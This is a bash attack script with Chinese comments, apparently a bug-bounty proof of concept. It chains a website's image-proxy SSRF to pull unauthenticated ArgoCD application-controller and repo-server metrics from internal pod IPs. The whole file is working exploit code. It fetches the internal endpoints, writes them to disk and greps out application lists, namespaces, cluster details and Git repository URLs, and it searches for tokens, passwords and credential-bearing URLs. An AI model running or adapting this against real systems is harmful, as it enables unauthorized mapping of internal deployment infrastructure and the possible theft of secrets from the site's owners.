#!/usr/bin/env bash
# ArgoCD application-controller(8082) / repo-server(8084) 指标未鉴权收割
# 用法: SSRF=https://site/cdn/images APP_HOST=cd.cluster.env.brand.pro \
#        CTRL_IP=10.x.x.x REPO_IP=10.x.x.x bash argocd_metrics_unauth_leak.sh
set -u
SSRF="${SSRF:?图片代理前缀，如 https://site/cdn/images}"
APP_HOST="${APP_HOST:?ArgoCD 前端主机名}"
CTRL_IP="${CTRL_IP:?application-controller Pod IP}"
REPO_IP="${REPO_IP:?repo-server Pod IP}"
OUT="${OUT:-./argocd_leak}"
mkdir -p "$OUT"
H=$(date +%s%N)

fetch() { # $1=缓存键后缀 $2=内网URL $3=落盘文件
  local key="$OUT/i${H}$1" u="$2" f="$3"
  local enc
  enc=$(python3 -c 'import sys,urllib.parse;print(urllib.parse.quote(sys.argv[1],safe=""))' "$u")
  curl -s --noproxy '*' -m 60 -o "$f" -w "HTTP=%{http_code} SIZE=%{size_download} -> $f\n" \
    "$SSRF/$key/?url=$enc"
}

echo "== 0) url 编码后的 url 形如: ?url=http%3A%2F%2Fhost%2Fpath%3Fa%3Db"
echo "== 1) 正控: ArgoCD 版本"
fetch "ctl"  "http://$APP_HOST/api/version"                    "$OUT/version.json"
echo "== 2) 对照: 官方 API 对匿名应被拒"
fetch "neg"  "http://$APP_HOST/api/v1/applications"            "$OUT/applications_anon.html"
echo "== 3) application-controller 指标"
fetch "m1"   "http://$CTRL_IP:8082/metrics"                    "$OUT/ctrl_metrics.txt"
echo "== 4) repo-server 指标"
fetch "m2"   "http://$REPO_IP:8084/metrics"                    "$OUT/repo_metrics.txt"

echo
echo "---- 应用清单 (name / namespace / repo / sync / health) ----"
grep -o 'argocd_app_info{[^}]*}' "$OUT/ctrl_metrics.txt" 2>/dev/null | head -100
echo
echo "---- dest_namespace 去重 ----"
grep -o 'dest_namespace="[^"]*"' "$OUT/ctrl_metrics.txt" 2>/dev/null | sort -u
echo
echo "---- 集群信息 ----"
grep -o 'argocd_cluster_info{[^}]*}' "$OUT/ctrl_metrics.txt" 2>/dev/null
echo
echo "---- Git 源 (8082 + 8084 合并去重) ----"
grep -ho 'repo="[^"]*"' "$OUT/ctrl_metrics.txt" "$OUT/repo_metrics.txt" 2>/dev/null | sort -u
echo
echo "---- 敏感性 grep (token/password/secret/@, 全 0 命中维持 medium) ----"
grep -Eic 'token=|password=|secret=|://[^/"]+:[^/"]+@' "$OUT/ctrl_metrics.txt" "$OUT/repo_metrics.txt" 2>/dev/null
